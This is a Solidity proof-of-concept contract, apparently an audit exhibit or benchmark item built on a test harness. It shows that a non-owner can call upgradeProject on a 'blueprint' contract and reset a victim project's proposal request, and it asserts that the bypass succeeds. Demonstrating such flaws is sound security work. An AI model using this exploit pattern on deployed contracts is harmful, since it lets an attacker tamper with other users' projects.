// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L03_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xA11CE);
    bytes32 private constant PROJECT_ID = keccak256("victim-project-l03");

    function _setupVictimProject() private {
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(
            PROJECT_ID,
            "base64RecParam",
            "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupVictimProject();

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(PROJECT_ID);
        assertTrue(beforeProposal != bytes32(0), "setup failed: no proposal request");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", PROJECT_ID);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-owner could not call upgradeProject");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(PROJECT_ID);
        assertEq(afterProposal, bytes32(0), "project proposal request was not reset");
    }
}
